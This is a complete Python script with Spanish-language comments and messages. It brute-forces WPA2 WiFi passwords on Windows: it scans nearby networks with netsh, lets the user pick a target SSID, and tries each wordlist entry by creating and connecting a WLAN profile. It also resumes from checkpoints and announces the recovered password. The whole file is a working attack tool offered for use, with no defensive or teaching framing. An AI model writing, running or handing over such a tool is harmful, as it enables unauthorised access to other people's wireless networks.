import subprocess
import time
import os
import sys
from itertools import islice

CONNECTION_TIMEOUT = 0.5
BATCH_SIZE = 100  # Procesar en lotes para mostrar progreso
CHECKPOINT_FILE = "checkpoint.txt"  # Guardar progreso


def obtener_tamaño_archivo(filepath):
    """Obtiene el tamaño del archivo en formato legible"""
    tamaño = os.path.getsize(filepath)
    for unidad in ['B', 'KB', 'MB', 'GB', 'TB']:
        if tamaño < 1024.0:
            return f"{tamaño:.2f} {unidad}"
        tamaño /= 1024.0


def contar_lineas_rapido(filepath):
    """Cuenta líneas sin cargar todo en memoria"""
    print("[*] Contando líneas del wordlist...")
    count = 0
    with open(filepath, 'rb') as f:
        buffer_size = 1024 * 1024  # 1MB buffer
        read_f = f.raw.read
        
        buf = read_f(buffer_size)
        while buf:
            count += buf.count(b'\n')
            buf = read_f(buffer_size)
    
    return count


def cargar_checkpoint():
    """Carga el último intento guardado"""
    if os.path.exists(CHECKPOINT_FILE):
        try:
            with open(CHECKPOINT_FILE, 'r') as f:
                linea = int(f.read().strip())
                print(f"[✓] Checkpoint encontrado: Continuando desde línea {linea}")
                return linea
        except:
            return 0
    return 0


def guardar_checkpoint(linea_actual):
    """Guarda el progreso actual"""
    try:
        with open(CHECKPOINT_FILE, 'w') as f:
            f.write(str(linea_actual))
    except:
        pass


def limpiar_checkpoint():
    """Elimina el archivo de checkpoint"""
    try:
        if os.path.exists(CHECKPOINT_FILE):
            os.remove(CHECKPOINT_FILE)
    except:
        pass


def escanear_redes():
    """Escanea y muestra las redes WiFi disponibles"""
    print("\n[*] Escaneando redes WiFi disponibles...\n")
    
    try:
        subprocess.run(
            ["netsh", "wlan", "scan"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=3
        )
        time.sleep(2)
        
        resultado = subprocess.run(
            ["netsh", "wlan", "show", "networks", "mode=bssid"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=5
        )
        
        if resultado.returncode != 0:
            print("[!] Error al escanear redes")
            return []
        
        salida = resultado.stdout.decode("cp1252", errors="ignore")
        
        redes = []
        lineas = salida.split('\n')
        red_actual = {}
        
        for linea in lineas:
            linea = linea.strip()
            
            if linea.startswith("SSID"):
                if red_actual and 'ssid' in red_actual:
                    redes.append(red_actual)
                
                partes = linea.split(":", 1)
                if len(partes) > 1:
                    ssid = partes[1].strip()
                    if ssid and ssid != "SSID":
                        red_actual = {'ssid': ssid}
                        
            elif "Tipo de red" in linea:
                partes = linea.split(":", 1)
                if len(partes) > 1:
                    red_actual['tipo'] = partes[1].strip()
                    
            elif "Autenticación" in linea or "Authentication" in linea:
                partes = linea.split(":", 1)
                if len(partes) > 1:
                    red_actual['auth'] = partes[1].strip()
                    
            elif "Cifrado" in linea or "Encryption" in linea:
                partes = linea.split(":", 1)
                if len(partes) > 1:
                    red_actual['cifrado'] = partes[1].strip()
                    
            elif "Señal" in linea or "Signal" in linea:
                partes = linea.split(":", 1)
                if len(partes) > 1:
                    red_actual['señal'] = partes[1].strip()
        
        if red_actual and 'ssid' in red_actual:
            redes.append(red_actual)
        
        if redes:
            print("┌" + "─" * 78 + "┐")
            print("│{:^78}│".format("REDES WIFI DISPONIBLES"))
            print("├" + "─" * 78 + "┤")
            
            for i, red in enumerate(redes, 1):
                ssid = red.get('ssid', 'N/A')
                tipo = red.get('tipo', 'N/A')
                auth = red.get('auth', 'N/A')
                cifrado = red.get('cifrado', 'N/A')
                señal = red.get('señal', 'N/A')
                
                print(f"│ [{i:2}] SSID: {ssid[:35]:<35}                         │")
                print(f"│      Tipo: {tipo:<15} Auth: {auth:<25}│")
                print(f"│      Cifrado: {cifrado:<12} Señal: {señal:<25}│")
                print("├" + "─" * 78 + "┤")
            
            print("└" + "─" * 78 + "┘\n")
            return [red.get('ssid') for red in redes]
        else:
            print("[!] No se encontraron redes WiFi\n")
            return []
            
    except subprocess.TimeoutExpired:
        print("[!] Timeout al escanear redes\n")
        return []
    except Exception as e:
        print(f"[!] Error al escanear: {e}\n")
        return []


def verificar_adaptador_wifi():
    """Verifica que el adaptador WiFi esté disponible"""
    try:
        resultado = subprocess.run(
            ["netsh", "wlan", "show", "interfaces"],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=3
        )
        
        if resultado.returncode != 0:
            return False
        
        salida = resultado.stdout.decode("cp1252", errors="ignore")
        if "no hay ninguna interfaz" in salida.lower():
            return False
            
        return True
    except:
        return False


def limpiar_perfil(ssid):
    """Elimina el perfil WiFi existente para evitar conflictos"""
    subprocess.run(
        ["netsh", "wlan", "delete", "profile", f"name={ssid}"],
        stdout=subprocess.DEVNULL, 
        stderr=subprocess.DEVNULL
    )


def crear_perfil(ssid, password):
    """Crea el archivo XML del perfil WiFi"""
    # Escapar caracteres especiales XML
    password_escaped = (password
                       .replace("&", "&amp;")
                       .replace("<", "&lt;")
                       .replace(">", "&gt;")
                       .replace('"', "&quot;")
                       .replace("'", "&apos;"))
    
    xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password_escaped}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>
"""
    try:
        with open("perfil.xml", "w", encoding="utf-8") as f:
            f.write(xml)
        return True
    except:
        return False


def probar_password(ssid, password, num, total):
    """Intenta conectar con una contraseña específica"""
    # Mostrar progreso más limpio
    porcentaje = (num / total) * 100
    print(f"[{num}/{total}] ({porcentaje:.2f}%) Probando: {password[:40]}")

    # Validar longitud mínima
    if len(password) < 8:
        print(f"            [⊘] Muy corta")
        return False

    if not crear_perfil(ssid, password):
        return False

    limpiar_perfil(ssid)

    try:
        subprocess.run(
            ["netsh", "wlan", "add", "profile", "filename=perfil.xml"], 
            stdout=subprocess.DEVNULL, 
            stderr=subprocess.DEVNULL,
            timeout=2
        )
    except:
        return False

    try:
        subprocess.run(
            ["netsh", "wlan", "connect", f"name={ssid}"],
            stdout=subprocess.PIPE, 
            stderr=subprocess.PIPE,
            timeout=2
        )
    except:
        pass

    time.sleep(CONNECTION_TIMEOUT)

    try:
        estado = subprocess.run(
            ["netsh", "wlan", "show", "interfaces"],
            stdout=subprocess.PIPE, 
            stderr=subprocess.PIPE,
            timeout=2
        ).stdout.decode("cp1252", errors="ignore")

        if ssid in estado and "conectado" in estado.lower():
            return True
    except:
        pass

    return False


def calcular_tiempo_estimado(intentos_realizados, tiempo_transcurrido, total):
    """Calcula el tiempo estimado restante"""
    if intentos_realizados == 0:
        return "Calculando..."
    
    tiempo_por_intento = tiempo_transcurrido / intentos_realizados
    intentos_restantes = total - intentos_realizados
    segundos_restantes = tiempo_por_intento * intentos_restantes
    
    horas = int(segundos_restantes // 3600)
    minutos = int((segundos_restantes % 3600) // 60)
    segundos = int(segundos_restantes % 60)
    
    return f"{horas}h {minutos}m {segundos}s"


def main():
    print("\n" + "="*70)
    print("    BRUTE FORCE WiFi WINDOWS - OPTIMIZADO PARA ARCHIVOS GRANDES")
    print("="*70)
    
    # Verificar adaptador WiFi
    if not verificar_adaptador_wifi():
        print("[!] Error: No se detectó adaptador WiFi")
        sys.exit(1)
    
    # Escanear redes disponibles
    redes_disponibles = escanear_redes()
    
    # Solicitar SSID objetivo
    print("\n" + "─"*70)
    if redes_disponibles:
        print("[*] Redes encontradas arriba. Puedes escribir el nombre o número.")
        ssid_input = input("[?] Ingresa el SSID objetivo: ").strip()
        
        # Verificar si ingresó un número
        if ssid_input.isdigit():
            indice = int(ssid_input) - 1
            if 0 <= indice < len(redes_disponibles):
                SSID = redes_disponibles[indice]
                print(f"[✓] Seleccionado: {SSID}")
            else:
                print("[!] Número inválido, usando input como SSID")
                SSID = ssid_input
        else:
            SSID = ssid_input
    else:
        SSID = input("[?] Ingresa el SSID objetivo: ").strip()
    
    if not SSID:
        print("[!] Error: Debes ingresar un SSID")
        sys.exit(1)
    
    # Solicitar archivo de wordlist
    WORDLIST = input("[?] Ingresa la ruta del wordlist (default: claves.txt): ").strip()
    if not WORDLIST:
        WORDLIST = "claves.txt"
    
    # Verificar wordlist
    if not os.path.exists(WORDLIST):
        print(f"[!] Error: El archivo '{WORDLIST}' no existe")
        sys.exit(1)

    # Información del archivo
    tamaño = obtener_tamaño_archivo(WORDLIST)
    print("\n" + "="*70)
    print(f"[*] SSID objetivo: {SSID}")
    print(f"[*] Wordlist: {WORDLIST} ({tamaño})")
    print(f"[*] Timeout: {CONNECTION_TIMEOUT}s")
    
    # Contar líneas (modo rápido para archivos grandes)
    total = contar_lineas_rapido(WORDLIST)
    print(f"[*] Total de contraseñas: {total:,}")
    
    # Verificar checkpoint
    inicio_desde = cargar_checkpoint()
    if inicio_desde > 0:
        respuesta = input(f"[?] ¿Continuar desde línea {inicio_desde}? (S/n): ").strip().lower()
        if respuesta == 'n':
            inicio_desde = 0
            limpiar_checkpoint()
    
    print("\n" + "="*70)
    print("    INICIANDO ATAQUE...")
    print("="*70 + "\n")

    tiempo_inicio = time.time()
    intentos = 0
    
    # Lectura en streaming (sin cargar todo en memoria)
    try:
        with open(WORDLIST, "r", encoding="utf-8", errors="ignore") as f:
            # Saltar líneas si hay checkpoint
            if inicio_desde > 0:
                print(f"[*] Saltando a línea {inicio_desde}...\n")
                for _ in islice(f, inicio_desde):
                    pass
            
            linea_actual = inicio_desde
            
            for line in f:
                linea_actual += 1
                intentos += 1
                pwd = line.strip()
                
                if not pwd:
                    continue
                
                if probar_password(SSID, pwd, linea_actual, total):
                    print("\n" + "="*70)
                    print(f"    [✔✔✔] CONTRASEÑA ENCONTRADA: {pwd}")
                    print("="*70 + "\n")
                    limpiar_checkpoint()
                    return
                
                # Guardar checkpoint cada 100 intentos
                if intentos % 100 == 0:
                    guardar_checkpoint(linea_actual)
                    tiempo_transcurrido = time.time() - tiempo_inicio
                    tiempo_estimado = calcular_tiempo_estimado(intentos, tiempo_transcurrido, total)
                    print(f"\n[→] Checkpoint guardado | Tiempo estimado restante: {tiempo_estimado}\n")
                
                time.sleep(0.3)

        print(f"\n[✘] No se encontró la contraseña en {total:,} intentos.")
        limpiar_checkpoint()
        
    except KeyboardInterrupt:
        print("\n\n[!] Proceso interrumpido por el usuario")
        print(f"[*] Progreso guardado en línea {linea_actual}")
        print(f"[*] Ejecuta nuevamente para continuar desde este punto")
        guardar_checkpoint(linea_actual)
    except Exception as e:
        print(f"\n[!] Error: {e}")
        guardar_checkpoint(linea_actual)
    finally:
        # Limpiar archivo temporal
        try:
            if os.path.exists("perfil.xml"):
                os.remove("perfil.xml")
        except:
            pass
        
        tiempo_total = time.time() - tiempo_inicio
        print(f"\n[*] Tiempo total: {tiempo_total/60:.2f} minutos")
        print(f"[*] Intentos realizados: {intentos:,}")


if __name__ == "__main__":
    try:
        import ctypes
        if not ctypes.windll.shell32.IsUserAnAdmin():
            print("[!] ADVERTENCIA: Requiere privilegios de administrador")
            print("[!] Haz clic derecho > Ejecutar como administrador\n")
    except:
        pass
    
    main()